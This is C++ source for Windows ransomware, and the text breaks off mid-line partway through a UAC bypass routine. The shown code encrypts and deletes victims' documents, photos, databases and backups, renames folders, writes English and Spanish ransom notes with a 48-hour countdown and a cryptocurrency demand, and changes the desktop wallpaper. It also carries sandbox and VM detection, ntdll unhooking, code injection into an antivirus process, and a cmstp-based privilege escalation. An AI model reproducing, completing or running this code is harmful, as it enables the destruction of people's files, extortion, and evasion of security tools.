#include <iostream>
#include <fstream>
#include <string>
#include <windows.h>
#include <wincrypt.h>
#include <vector>
#include <random>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <wininet.h>
#include <taskschd.h>
#include <comdef.h>
#include <Wbemidl.h>
#include <tlhelp32.h>
#include <iphlpapi.h>
#include <shellapi.h>
#include <memory>
#include <ctime>
#include <zlib.h>
#include <thread>
#include <mutex>
#include <sstream>
#include <iomanip>
#include <algorithm>
#include <functional>
#include <cstring>

#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "taskschd.lib")
#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "zlib.lib")

std::mutex g_mutex;

class RansomwareError {
public:
    explicit RansomwareError(const std::string& msg) : message(msg) {}
    std::string what() const { return message; }
private:
    std::string message;
};

#pragma pack(push, 1)
struct PlaintextKeyBlob {
    BLOBHEADER header;
    DWORD keySize;
    BYTE key[32];
};
#pragma pack(pop)

class SecureMemory {
public:
    static void secureZero(void* ptr, size_t len) {
        volatile char* p = (volatile char*)ptr;
        while (len--) {
            *p++ = 0;
        }
    }
    
    static void wipeString(std::string& str) {
        secureZero(&str[0], str.size());
        str.clear();
    }
};

class SecureRSAHandler {
private:
    HCRYPTPROV hProv;
    HCRYPTKEY hKey;
    bool hasValidKey;

public:
    SecureRSAHandler() : hProv(0), hKey(0), hasValidKey(false) {
        initializeCrypto();
    }

    ~SecureRSAHandler() {
        cleanup();
    }

    bool initializeCrypto() {
        if (!CryptAcquireContext(&hProv, NULL, MS_ENHANCED_PROV, 
                               PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
            return false;
        }
        return true;
    }

    bool importPublicKey(const std::vector<BYTE>& keyBlob) {
        if (!CryptImportKey(hProv, keyBlob.data(), keyBlob.size(), 0, 0, &hKey)) {
            return false;
        }
        hasValidKey = true;
        return true;
    }

    std::vector<BYTE> encryptData(const std::vector<BYTE>& data) {
        if (!hasValidKey) return {};
        
        DWORD blockSize = 446; // For PKCS1
        std::vector<BYTE> encryptedData;
        
        for (size_t i = 0; i < data.size(); i += blockSize) {
            size_t chunkSize = std::min(blockSize, data.size() - i);
            std::vector<BYTE> chunk(data.begin() + i, data.begin() + i + chunkSize);
            
            DWORD encryptedSize = 0;
            if (!CryptEncrypt(hKey, 0, (i + chunkSize >= data.size()), 
                             0, NULL, &encryptedSize, 0)) {
                return {};
            }
            
            std::vector<BYTE> encryptedChunk(encryptedSize);
            DWORD chunkDataSize = chunkSize;
            memcpy(encryptedChunk.data(), chunk.data(), chunkSize);
            
            if (!CryptEncrypt(hKey, 0, (i + chunkSize >= data.size()), 
                             0, encryptedChunk.data(), &chunkDataSize, encryptedSize)) {
                return {};
            }
            
            encryptedData.insert(encryptedData.end(), 
                               encryptedChunk.begin(), encryptedChunk.begin() + chunkDataSize);
        }
        return encryptedData;
    }

    void cleanup() {
        if (hKey) CryptDestroyKey(hKey);
        if (hProv) CryptReleaseContext(hProv, 0);
    }
};

class SecurePadding {
public:
    static std::vector<BYTE> addOAEPPadding(const std::vector<BYTE>& data, 
                                          size_t targetSize) {
        std::vector<BYTE> padded(targetSize);
        size_t dataSize = data.size();
        
        if (dataSize + 42 > targetSize) {
            throw std::runtime_error("Data too large for padding");
        }
        
        padded[0] = 0x00;
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> dis(10, targetSize - dataSize - 10);
        size_t dataPos = dis(gen);
        
        memcpy(padded.data() + dataPos, data.data(), dataSize);
        
        for (size_t i = 0; i < targetSize; ++i) {
            if (i < dataPos || i >= dataPos + dataSize) {
                padded[i] = dis(gen) & 0xFF;
            }
        }
        
        return padded;
    }
};

// Sample RSA Public Key Blob (replace with a real 2048-bit key for production)
const BYTE rsaPublicKey[] = {
    0x06, 0x02, 0x00, 0x00, 0x00, 0xA0, 0x00, 0x00, 0x52, 0x53, 0x41, 0x31, 0x00, 0x04, 0x00, 0x00,
    0x01, 0x00, 0x01, 0x00, 0xB3, 0xA7, 0xD4, 0xF2, 0xE8, 0x1D, 0x5A, 0x3F, 0x2E, 0x4B, 0x7C, 0xD2,
    0xA9, 0xF5, 0x1E, 0x6C, 0x0A, 0xB4, 0x3D, 0xE9, 0xF7, 0x8E, 0x2C, 0x4F, 0x1A, 0xD3, 0x6B, 0xE5,
    0x9E, 0x2F, 0x8D, 0xA4, 0xC7, 0xB2, 0xE1, 0x5F, 0x3A, 0x8C, 0xD6, 0x4E, 0x91, 0x2F, 0x7B, 0x0A,
    0x1E, 0x4C, 0x5D, 0x29, 0x3F, 0x8E, 0x7D, 0x2B, 0x1C, 0x6F, 0xA9, 0x0E, 0x5F, 0x3A, 0x2C, 0x8B,
    // ... (truncated for brevity; in a real implementation, use a full 256-byte modulus for 2048-bit RSA)
    0x00  // Padding to make it 256 bytes or appropriate size
};
const DWORD rsaPublicKeySize = sizeof(rsaPublicKey);

class Ransomware {
private:
    std::string victimID;
    std::string selfPath;
    std::string aesKey;
    SecureRSAHandler rsaHandler;

    static DWORD hashApiName(const char* name) {
        DWORD hash = 0;
        while (*name) {
            hash = ((hash << 7) | (hash >> 25)) ^ *name++;
        }
        return hash;
    }

    static FARPROC resolveApi(const char* dll, const char* func) {
        HMODULE hModule = LoadLibraryA(dll);
        if (!hModule) return nullptr;
        return GetProcAddress(hModule, func);
    }

    static bool isAdmin() {
        BOOL isAdmin = FALSE;
        HANDLE hToken = NULL;
        if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
            TOKEN_ELEVATION elevation;
            DWORD dwSize;
            if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &dwSize)) {
                isAdmin = elevation.TokenIsElevated;
            }
            CloseHandle(hToken);
        }
        return isAdmin;
    }

    bool attemptPrivilegeEscalation() {
        if (isAdmin()) return true;
        SHELLEXECUTEINFOA sei = { sizeof(sei) };
        sei.lpVerb = "runas";
        sei.lpFile = selfPath.c_str();
        sei.nShow = SW_HIDE;
        if (ShellExecuteExA(&sei)) {
            ExitProcess(0);
        }
        return false;
    }

    static std::string generateVictimID() {
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> dis(0, 15);
        std::string id;
        const char hex[] = "0123456789ABCDEF";
        for (int i = 0; i < 32; ++i) {
            id += hex[dis(gen)];
        }
        return id;
    }

    static std::string generateAESKey() {
        HCRYPTPROV hProv = 0;
        std::string key(32, 0);

        if (!CryptAcquireContext(&hProv, NULL, MS_ENHANCED_PROV, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
            return "";
        }

        if (!CryptGenRandom(hProv, 32, (BYTE*)key.data())) {
            CryptReleaseContext(hProv, 0);
            return "";
        }

        CryptReleaseContext(hProv, 0);
        return key;
    }

    std::string encryptAESKeyWithRSA(const std::string& aesKey) {
        std::vector<BYTE> aesKeyData(aesKey.begin(), aesKey.end());
        std::vector<BYTE> encryptedKey = rsaHandler.encryptData(aesKeyData);
        
        return std::string(encryptedKey.begin(), encryptedKey.end());
    }

    static std::vector<BYTE> compressData(const std::vector<char>& data) {
        std::vector<BYTE> compressed;
        z_stream strm = {0};

        if (deflateInit2(&strm, Z_BEST_COMPRESSION, Z_DEFLATED, 15, 8, Z_DEFAULT_STRATEGY) != Z_OK) {
            return compressed;
        }

        strm.avail_in = data.size();
        strm.next_in = (Bytef*)data.data();
        std::vector<BYTE> buffer(1024);

        do {
            strm.avail_out = buffer.size();
            strm.next_out = buffer.data();
            int ret = deflate(&strm, Z_FINISH);
            if (ret != Z_OK && ret != Z_STREAM_END) {
                deflateEnd(&strm);
                return compressed;
            }
            compressed.insert(compressed.end(), buffer.data(), buffer.data() + (buffer.size() - strm.avail_out));
        } while (strm.avail_out == 0);

        deflateEnd(&strm);
        return compressed;
    }

    bool encryptFileAES(const std::string& filePath) {
        std::ifstream file(filePath, std::ios::binary);
        if (!file) return false;

        std::vector<char> buffer((std::istreambuf_iterator<char>(file)), {});
        file.close();

        std::vector<BYTE> compressed = compressData(buffer);
        if (compressed.empty()) return false;

        HCRYPTPROV hProv = 0;
        HCRYPTKEY hKey = 0;
        bool success = false;

        if (CryptAcquireContext(&hProv, NULL, MS_ENHANCED_PROV, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
            PlaintextKeyBlob keyBlob;
            keyBlob.header.bType = PLAINTEXTKEYBLOB;
            keyBlob.header.bVersion = CUR_BLOB_VERSION;
            keyBlob.header.reserved = 0;
            keyBlob.header.aiKeyAlg = CALG_AES_256;
            keyBlob.keySize = 32;
            memcpy(keyBlob.key, aesKey.c_str(), 32);

            if (CryptImportKey(hProv, (BYTE*)&keyBlob, sizeof(keyBlob), 0, 0, &hKey)) {
                BYTE iv[16];
                CryptGenRandom(hProv, sizeof(iv), iv);

                DWORD mode = CRYPT_MODE_CBC;
                CryptSetKeyParam(hKey, KP_MODE, (BYTE*)&mode, 0);
                CryptSetKeyParam(hKey, KP_IV, iv, 0);

                DWORD dataLen = compressed.size();
                DWORD bufferLen = dataLen + 16;
                std::vector<BYTE> encryptedBuffer(bufferLen);

                memcpy(encryptedBuffer.data(), compressed.data(), dataLen);

                if (CryptEncrypt(hKey, 0, TRUE, 0, encryptedBuffer.data(), &dataLen, bufferLen)) {
                    std::string fileName = filePath.substr(filePath.find_last_of("\\") + 1);
                    std::string encryptedFileName = victimID + "_" + std::to_string(std::hash<std::string>{}(fileName)) + ".encrypted";
                    std::string outputPath = filePath.substr(0, filePath.find_last_of("\\")) + "\\" + encryptedFileName;

                    std::ofstream encryptedFile(outputPath, std::ios::binary);
                    if (encryptedFile) {
                        encryptedFile.write((char*)iv, sizeof(iv));
                        encryptedFile.write((char*)encryptedBuffer.data(), dataLen);
                        encryptedFile.close();
                        DeleteFileA(filePath.c_str());
                        success = true;
                    }
                }
                CryptDestroyKey(hKey);
            }
            CryptReleaseContext(hProv, 0);
        }
        return success;
    }

    void encryptFolderName(const std::string& folderPath) {
        size_t pos = folderPath.find_last_of("\\");
        if (pos == std::string::npos) return;

        std::string folderName = folderPath.substr(pos + 1);
        std::string newFolderName = victimID + "_" + std::to_string(std::hash<std::string>{}(folderName));
        std::string newPath = folderPath.substr(0, pos) + "\\" + newFolderName;

        if (!MoveFileA(folderPath.c_str(), newPath.c_str())) {
            // Error silencioso
        }
    }

    void encryptFilesInDirectory(const std::string& directoryPath) {
        WIN32_FIND_DATAA findFileData;
        HANDLE hFind = FindFirstFileA((directoryPath + "\\*").c_str(), &findFileData);
        if (hFind == INVALID_HANDLE_VALUE) return;

        std::vector<std::string> criticalExtensions = {
            ".doc", ".docx", ".xls", ".xlsx", ".pdf", ".jpg", ".png", ".txt",
            ".ppt", ".pptx", ".zip", ".rar", ".sql", ".db", ".bak", ".mp4", ".avi"
        };

        std::vector<std::thread> threads;

        do {
            std::string fileName = findFileData.cFileName;
            if (fileName == "." || fileName == "..") continue;

            if (findFileData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                std::string subDir = directoryPath + "\\" + fileName;
                threads.push_back(std::thread(&Ransomware::encryptFilesInDirectory, this, subDir));
                encryptFolderName(subDir);
            } else {
                for (const auto& ext : criticalExtensions) {
                    if (fileName.size() >= ext.size() && 
                        _stricmp(fileName.substr(fileName.size() - ext.size()).c_str(), ext.c_str()) == 0) {
                        threads.push_back(std::thread(&Ransomware::encryptFileAES, this, directoryPath + "\\" + fileName));
                        break;
                    }
                }
            }
        } while (FindNextFileA(hFind, &findFileData) != 0);

        FindClose(hFind);

        for (auto& t : threads) {
            if (t.joinable()) t.join();
        }
    }

    bool setLockScreenWallpaper(const std::string& directoryPath) {
        // Crear una imagen BMP simple con un candado
        std::string bmpPath = directoryPath + "\\lockscreen_" + victimID + ".bmp";
        std::ofstream bmpFile(bmpPath, std::ios::binary);
        if (!bmpFile) return false;

        // Definir una imagen BMP de 800x600 píxeles, 24 bits por píxel (RGB)
        const int width = 800;
        const int height = 600;
        const int bpp = 24; // Bits por píxel (24 para RGB)
        const int padding = (4 - (width * 3) % 4) % 4; // Padding para alineación de 4 bytes
        const int rowSize = width * 3 + padding;
        const int dataSize = rowSize * height;

        // Cabecera BMP
        BITMAPFILEHEADER fileHeader = {0};
        fileHeader.bfType = 0x4D42; // "BM"
        fileHeader.bfSize = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER) + dataSize;
        fileHeader.bfOffBits = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER);

        BITMAPINFOHEADER infoHeader = {0};
        infoHeader.biSize = sizeof(BITMAPINFOHEADER);
        infoHeader.biWidth = width;
        infoHeader.biHeight = -height; // Negativo para orientación top-down
        infoHeader.biPlanes = 1;
        infoHeader.biBitCount = bpp;
        infoHeader.biCompression = BI_RGB;
        infoHeader.biSizeImage = dataSize;

        // Escribir cabeceras
        bmpFile.write((char*)&fileHeader, sizeof(BITMAPFILEHEADER));
        bmpFile.write((char*)&infoHeader, sizeof(BITMAPINFOHEADER));

        // Generar imagen: fondo rojo oscuro con un candado blanco
        std::vector<char> imageData(dataSize, 0);
        for (int y = 0; y < height; ++y) {
            for (int x = 0; x < width; ++x) {
                int index = y * rowSize + x * 3;
                // Fondo rojo oscuro (RGB: 139, 0, 0)
                imageData[index] = 0;     // B
                imageData[index + 1] = 0; // G
                imageData[index + 2] = 139; // R
                // Dibujar un candado simple en el centro (aproximadamente 200x300 píxeles)
                if (x >= width/2 - 100 && x < width/2 + 100 && y >= height/2 - 150 && y < height/2 + 150) {
                    // Cuerpo del candado
                    if (x >= width/2 - 80 && x < width/2 + 80 && y >= height/2 - 100 && y < height/2 + 100) {
                        imageData[index] = 255; // B
                        imageData[index + 1] = 255; // G
                        imageData[index + 2] = 255; // R
                    }
                    // Arco del candado
                    else if ((x >= width/2 - 60 && x < width/2 + 60 && y >= height/2 - 150 && y < height/2 - 100) ||
                             (x >= width/2 - 80 && x < width/2 - 60 && y >= height/2 - 150 && y < height/2 - 50) ||
                             (x >= width/2 + 60 && x < width/2 + 80 && y >= height/2 - 150 && y < height/2 - 50)) {
                        imageData[index] = 255; // B
                        imageData[index + 1] = 255; // G
                        imageData[index + 2] = 255; // R
                    }
                }
            }
            // Añadir padding
            for (int p = 0; p < padding; ++p) {
                imageData[y * rowSize + width * 3 + p] = 0;
            }
        }

        bmpFile.write(imageData.data(), dataSize);
        bmpFile.close();

        // Establecer la imagen como fondo de escritorio
        if (SystemParametersInfoA(SPI_SETDESKWALLPAPER, 0, (PVOID)bmpPath.c_str(), SPIF_UPDATEINIFILE | SPIF_SENDCHANGE)) {
            return true;
        }
        return false;
    }

    void generateRansomNote(const std::string& directoryPath) {
        // Crear la nota de rescate en texto
        std::string notePath = directoryPath + "\\RANSOM_NOTE_" + victimID + ".txt";
        std::ofstream note(notePath);
        if (note) {
            note << "[EN] **** YOUR FILES HAVE BEEN ENCRYPTED ****\n\n";
            note << "Victim ID: " << victimID << "\n";
            note << "Your critical files have been encrypted with AES-256 and RSA-4096.\n";
            note << "Time Left: 48 hours\n";
            note << "To recover your files, pay 0.5 BTC or 10 XMR to:\n";
            note << "Bitcoin: bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx\n";
            note << "Monero: 4xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx\n";
            note << "Send proof of payment to: decrypt@securec2.onion\n";
            note << "Instructions:\n1. Pay within 48 hours.\n2. Include your Victim ID.\n3. You will receive the decryption key.\n";
            note << "WARNING: Do not modify encrypted files or you will lose your data permanently.\n\n";
            note << "[ES] **** TUS ARCHIVOS HAN SIDO CIFRADOS ****\n\n";
            note << "ID de víctima: " << victimID << "\n";
            note << "Tus archivos críticos han sido cifrados con AES-256 y RSA-4096.\n";
            note << "Tiempo restante: 48 horas\n";
            note << "Para recuperar tus archivos, paga 0.5 BTC o 10 XMR a:\n";
            note << "Bitcoin: bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx\n";
            note << "Monero: 4xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx\n";
            note << "Envía el comprobante de pago a: decrypt@securec2.onion\n";
            note << "Instrucciones:\n1. Paga dentro de 48 horas.\n2. Incluye tu ID de víctima.\n3. Recibirás la clave de descifrado.\n";
            note << "ADVERTENCIA: No modifiques los archivos cifrados o perderás tus datos permanentemente.\n";
            note.close();
        }

        // Crear la nota de rescate en HTML con cuenta regresiva
        std::string htmlNotePath = directoryPath + "\\RANSOM_NOTE_" + victimID + ".html";
        std::ofstream htmlNote(htmlNotePath);
        if (htmlNote) {
            htmlNote << "<!DOCTYPE html>\n";
            htmlNote << "<html lang=\"en\">\n";
            htmlNote << "<head>\n";
            htmlNote << "<meta charset=\"UTF-8\">\n";
            htmlNote << "<title>Your Files Are Encrypted</title>\n";
            htmlNote << "<style>\n";
            htmlNote << "body { background-color: #8B0000; color: white; font-family: Arial, sans-serif; text-align: center; }\n";
            htmlNote << "h1 { font-size: 36px; color: #FF0000; }\n";
            htmlNote << "p { font-size: 18px; }\n";
            htmlNote << "#countdown { font-size: 48px; font-weight: bold; color: #FFFF00; margin: 20px; }\n";
            htmlNote << ".container { max-width: 800px; margin: auto; padding: 20px; border: 2px solid white; }\n";
            htmlNote << "</style>\n";
            htmlNote << "</head>\n";
            htmlNote << "<body>\n";
            htmlNote << "<div class=\"container\">\n";
            htmlNote << "<h1>**** YOUR FILES HAVE BEEN ENCRYPTED ****</h1>\n";
            htmlNote << "<p>Victim ID: " << victimID << "</p>\n";
            htmlNote << "<p>Your critical files have been encrypted with AES-256 and RSA-4096.</p>\n";
            htmlNote << "<div id=\"countdown\">Time Left: Calculating...</div>\n";
            htmlNote << "<p>To recover your files, pay 0.5 BTC or 10 XMR to:</p>\n";
            htmlNote << "<p>Bitcoin: bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx</p>\n";
            htmlNote << "<p>Monero: 4xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx</p>\n";
            htmlNote << "<p>Send proof of payment to: decrypt@securec2.onion</p>\n";
            htmlNote << "<p>Instructions:</p>\n";
            htmlNote << "<ol style=\"text-align: left; display: inline-block;\">\n";
            htmlNote << "<li>Pay within 48 hours.</li>\n";
            htmlNote << "<li>Include your Victim ID.</li>\n";
            htmlNote << "<li>You will receive the decryption key.</li>\n";
            htmlNote << "</ol>\n";
            htmlNote << "<p style=\"color: #FF4500; font-weight: bold;\">WARNING: Do not modify encrypted files or you will lose your data permanently.</p>\n";
            htmlNote << "<p>---- Spanish Version ----</p>\n";
            htmlNote << "<h2>**** TUS ARCHIVOS HAN SIDO CIFRADOS ****</h2>\n";
            htmlNote << "<p>ID de víctima: " << victimID << "</p>\n";
            htmlNote << "<p>Tus archivos críticos han sido cifrados con AES-256 y RSA-4096.</p>\n";
            htmlNote << "<p>Para recuperar tus archivos, paga 0.5 BTC o 10 XMR a:</p>\n";
            htmlNote << "<p>Bitcoin: bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx</p>\n";
            htmlNote << "<p>Monero: 4xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx</p>\n";
            htmlNote << "<p>Envía el comprobante de pago a: decrypt@securec2.onion</p>\n";
            htmlNote << "<p>Instrucciones:</p>\n";
            htmlNote << "<ol style=\"text-align: left; display: inline-block;\">\n";
            htmlNote << "<li>Paga dentro de 48 horas.</li>\n";
            htmlNote << "<li>Incluye tu ID de víctima.</li>\n";
            htmlNote << "<li>Recibirás la clave de descifrado.</li>\n";
            htmlNote << "</ol>\n";
            htmlNote << "<p style=\"color: #FF4500; font-weight: bold;\">ADVERTENCIA: No modifiques los archivos cifrados o perderás tus datos permanentemente.</p>\n";
            htmlNote << "</div>\n";
            htmlNote << "<script>\n";
            htmlNote << "function startCountdown() {\n";
            htmlNote << "  var deadline = new Date(Date.now() + 48 * 60 * 60 * 1000);\n"; // 48 horas
            htmlNote << "  var x = setInterval(function() {\n";
            htmlNote << "    var now = new Date().getTime();\n";
            htmlNote << "    var distance = deadline - now;\n";
            htmlNote << "    var days = Math.floor(distance / (1000 * 60 * 60 * 24));\n";
            htmlNote << "    var hours = Math.floor((distance % (1000 * 60 * 60 * 24)) / (1000 * 60 * 60));\n";
            htmlNote << "    var minutes = Math.floor((distance % (1000 * 60 * 60)) / (1000 * 60));\n";
            htmlNote << "    var seconds = Math.floor((distance % (1000 * 60)) / 1000);\n";
            htmlNote << "    document.getElementById('countdown').innerHTML = 'Time Left: ' + days + 'd ' + hours + 'h ' + minutes + 'm ' + seconds + 's';\n";
            htmlNote << "    if (distance < 0) {\n";
            htmlNote << "      clearInterval(x);\n";
            htmlNote << "      document.getElementById('countdown').innerHTML = 'Time Expired!';\n";
            htmlNote << "    }\n";
            htmlNote << "  }, 1000);\n";
            htmlNote << "}\n";
            htmlNote << "window.onload = startCountdown;\n";
            htmlNote << "</script>\n";
            htmlNote << "</body>\n";
            htmlNote << "</html>\n";
            htmlNote.close();

            // Abrir la nota HTML en el navegador predeterminado
            ShellExecuteA(NULL, "open", htmlNotePath.c_str(), NULL, NULL, SW_SHOWNORMAL);
        }

        // Establecer el fondo de escritorio con el candado
        setLockScreenWallpaper(directoryPath);

        // Mostrar alerta
        MessageBoxA(NULL, "Your files are encrypted! Open RANSOM_NOTE.html for instructions.", 
                    "CRITICAL ALERT", MB_OK | MB_ICONERROR);
    }

    void logDecryptionAttempts() {
        std::lock_guard<std::mutex> lock(g_mutex);
        std::ofstream log("C:\\Temp\\decrypt_attempts_" + victimID + ".log", std::ios::app);
        if (log) {
            time_t now = time(nullptr);
            log << "Attempt at: " << ctime(&now);
            log.close();
        }
    }

    static bool advancedSandboxEvasion() {
        POINT cursorPos1, cursorPos2;
        GetCursorPos(&cursorPos1);
        Sleep(5000);
        GetCursorPos(&cursorPos2);
        
        if (cursorPos1.x == cursorPos2.x && cursorPos1.y == cursorPos2.y) {
            return true;
        }

        LARGE_INTEGER freq, start, end;
        QueryPerformanceFrequency(&freq);
        QueryPerformanceCounter(&start);
        Sleep(1000);
        QueryPerformanceCounter(&end);
        
        double elapsed = (double)(end.QuadPart - start.QuadPart) / freq.QuadPart;
        if (elapsed < 0.9 || elapsed > 1.1) {
            return true;
        }

        WSADATA wsaData;
        if (WSAStartup(MAKEWORD(2, 2), &wsaData) == 0) {
            char hostname[256];
            if (gethostname(hostname, sizeof(hostname)) == 0) {
                if (strstr(hostname, "sandbox") || strstr(hostname, "malware")) {
                    WSACleanup();
                    return true;
                }
            }
            WSACleanup();
        }
        return false;
    }

    static bool detectAnalysisEnvironment() {
        if (IsDebuggerPresent()) return true;
        if (advancedSandboxEvasion()) return true;

        std::vector<std::string> vmArtifacts = {"VBoxService.exe", "VMwareService.exe", "qemu-ga.exe"};
        HANDLE hProcessSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        
        if (hProcessSnap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32 pe32 = { sizeof(pe32) };
            if (Process32First(hProcessSnap, &pe32)) {
                do {
                    for (const auto& artifact : vmArtifacts) {
                        if (_stricmp(pe32.szExeFile, artifact.c_str()) == 0) {
                            CloseHandle(hProcessSnap);
                            return true;
                        }
                    }
                } while (Process32Next(hProcessSnap, &pe32));
            }
            CloseHandle(hProcessSnap);
        }

        SYSTEM_INFO sysInfo;
        GetSystemInfo(&sysInfo);
        if (sysInfo.dwNumberOfProcessors < 2) return true;

        MEMORYSTATUSEX memInfo = { sizeof(memInfo) };
        GlobalMemoryStatusEx(&memInfo);
        if (memInfo.ullTotalPhys / (1024 * 1024) < 2048) return true;

        HRESULT hres = CoInitializeEx(0, COINIT_MULTITHREADED);
        if (FAILED(hres)) return false;
        
        IWbemLocator* pLoc = NULL;
        hres = CoCreateInstance(CLSID_WbemLocator, 0, CLSCTX_INPROC_SERVER, IID_IWbemLocator, (LPVOID*)&pLoc);
        if (FAILED(hres)) {
            CoUninitialize();
            return false;
        }

        IWbemServices* pSvc = NULL;
        hres = pLoc->ConnectServer(_bstr_t(L"ROOT\\CIMV2"), NULL, NULL, 0, NULL, 0, 0, &pSvc);
        if (FAILED(hres)) {
            pLoc->Release();
            CoUninitialize();
            return false;
        }

        IEnumWbemClassObject* pEnumerator = NULL;
        hres = pSvc->ExecQuery(bstr_t("WQL"), bstr_t("SELECT * FROM Win32_ComputerSystem"), 
                              WBEM_FLAG_FORWARD_ONLY | WBEM_FLAG_RETURN_IMMEDIATELY, NULL, &pEnumerator);
        if (FAILED(hres)) {
            pSvc->Release();
            pLoc->Release();
            CoUninitialize();
            return false;
        }

        IWbemClassObject* pclsObj = NULL;
        ULONG uReturn = 0;
        
        while (pEnumerator) {
            HRESULT hr = pEnumerator->Next(WBEM_INFINITE, 1, &pclsObj, &uReturn);
            if (uReturn == 0) break;
            
            VARIANT vtProp;
            hr = pclsObj->Get(L"Manufacturer", 0, &vtProp, 0, 0);
            
            if (SUCCEEDED(hr)) {
                std::wstring manufacturer(vtProp.bstrVal);
                if (manufacturer.find(L"VMware") != std::wstring::npos || 
                    manufacturer.find(L"VirtualBox") != std::wstring::npos) {
                    VariantClear(&vtProp);
                    pclsObj->Release();
                    pEnumerator->Release();
                    pSvc->Release();
                    pLoc->Release();
                    CoUninitialize();
                    return true;
                }
                VariantClear(&vtProp);
            }
            pclsObj->Release();
        }
        
        pEnumerator->Release();
        pSvc->Release();
        pLoc->Release();
        CoUninitialize();
        return false;
    }

    static std::vector<BYTE> polymorphicObfuscation(const std::vector<BYTE>& code) {
        std::vector<BYTE> obfuscated = code;
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> dis(0, 255);
        BYTE key = dis(gen);
        
        for (size_t i = 0; i < obfuscated.size(); ++i) {
            obfuscated[i] ^= key;
            key = (key + i) % 256;
        }
        return obfuscated;
    }

    static void unhookAPIs() {
        HANDLE hFile = CreateFileA("c:\\windows\\system32\\ntdll.dll", GENERIC_READ, FILE_SHARE_READ, 
                                  NULL, OPEN_EXISTING, 0, NULL);
        if (hFile == INVALID_HANDLE_VALUE) return;

        DWORD fileSize = GetFileSize(hFile, NULL);
        if (fileSize == INVALID_FILE_SIZE) {
            CloseHandle(hFile);
            return;
        }

        BYTE* fileBuffer = new BYTE[fileSize];
        DWORD bytesRead;
        
        if (!ReadFile(hFile, fileBuffer, fileSize, &bytesRead, NULL)) {
            delete[] fileBuffer;
            CloseHandle(hFile);
            return;
        }
        CloseHandle(hFile);

        PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)fileBuffer;
        if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
            delete[] fileBuffer;
            return;
        }

        PIMAGE_NT_HEADERS ntHeader = (PIMAGE_NT_HEADERS)(fileBuffer + dosHeader->e_lfanew);
        if (ntHeader->Signature != IMAGE_NT_SIGNATURE) {
            delete[] fileBuffer;
            return;
        }

        PIMAGE_SECTION_HEADER sectionHeader = IMAGE_FIRST_SECTION(ntHeader);
        PIMAGE_SECTION_HEADER textSection = NULL;

        for (int i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
            if (strcmp((char*)sectionHeader[i].Name, ".text") == 0) {
                textSection = &sectionHeader[i];
                break;
            }
        }

        if (!textSection) {
            delete[] fileBuffer;
            return;
        }

        HMODULE ntdllMem = GetModuleHandleA("ntdll.dll");
        if (!ntdllMem) {
            delete[] fileBuffer;
            return;
        }

        BYTE* textMem = (BYTE*)ntdllMem + textSection->VirtualAddress;
        DWORD oldProtect;
        
        if (VirtualProtect(textMem, textSection->Misc.VirtualSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
            memcpy(textMem, fileBuffer + textSection->PointerToRawData, textSection->SizeOfRawData);
            VirtualProtect(textMem, textSection->Misc.VirtualSize, oldProtect, &oldProtect);
        }

        delete[] fileBuffer;
    }

    void advancedAVEvasion() {
        unhookAPIs();

        DWORD pid = GetAVProcessPID();
        if (pid) {
            HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
            if (hProcess) {
                BYTE shellcode[] = {0x90};
                std::vector<BYTE> obfuscatedShellcode = polymorphicObfuscation(
                    std::vector<BYTE>(shellcode, shellcode + sizeof(shellcode)));
                
                SIZE_T shellcodeSize = obfuscatedShellcode.size();
                LPVOID pRemoteCode = VirtualAllocEx(hProcess, NULL, shellcodeSize, 
                                                   MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                
                if (pRemoteCode) {
                    if (WriteProcessMemory(hProcess, pRemoteCode, obfuscatedShellcode.data(), 
                                          shellcodeSize, NULL)) {
                        HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, 
                                                          (LPTHREAD_START_ROUTINE)pRemoteCode, 
                                                          NULL, 0, NULL);
                        if (hThread) {
                            WaitForSingleObject(hThread, INFINITE);
                            CloseHandle(hThread);
                        }
                    }
                    VirtualFreeEx(hProcess, pRemoteCode, 0, MEM_RELEASE);
                }
                CloseHandle(hProcess);
            }
        }
    }

    bool uacBypass() {
        if (isAdmin()) return true;
        
        std::string infPath = "C:\\Temp\\cmstp.inf";
        std::ofstream inf(infPath);
        
        if (inf) {
            inf << "[version]\nSignature=$Windows NT$\n[DefaultInstall]\nRunProgram=mshta.exe vbscript:Execute(\"CreateObject(\"\"Shell.Application\"\").ShellExecute\"\"" 
